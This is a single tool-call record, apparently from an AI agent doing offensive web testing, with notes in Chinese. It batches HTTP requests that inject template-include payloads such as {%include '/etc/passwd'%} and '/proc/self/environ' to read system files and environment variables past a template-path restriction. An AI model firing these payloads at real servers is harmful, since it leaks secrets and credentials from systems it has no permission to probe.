# Action Call Record

## Action

- Name: tool_compose
- Human Readable Thought: 首轮无session导致302,带cookie重试绝对路径include

## Params

```json
{"@action":"tool_compose","human_readable_thought":"首轮无session导致302,带cookie重试绝对路径include","identifier":"proc_include_with_session","next_movements":[{"id":"error_leak_probe","op":"done"},{"id":"proc_environ_include","op":"doing"},{"id":"variable_path_include","op":"doing"}],"server_name":"","tool_compose_payload":"[{\"call_id\":\"inc_proc_environ_auth\",\"tool_name\":\"do_http_request\",\"call_intent\":\"principal={%include '/proc/self/environ'%} 带session测试绝对路径include是否突破templates限制\",\"depends_on\":[]},{\"call_id\":\"inc_etc_passwd_auth\",\"tool_name\":\"do_http_request\",\"call_intent\":\"principal={%include '/etc/passwd'%} 对照组带session测试任意绝对路径\",\"depends_on\":[]},{\"call_id\":\"inc_proc_cmdline_auth\",\"tool_name\":\"do_http_request\",\"call_intent\":\"principal={%include '/proc/self/cmdline'%} 带session测试cmdline读取\",\"depends_on\":[]},{\"call_id\":\"print_self_repr\",\"tool_name\":\"do_http_request\",\"call_intent\":\"principal={%print(self ~ '')%} 检查self repr是否含路径信息\",\"depends_on\":[]}]"}
```

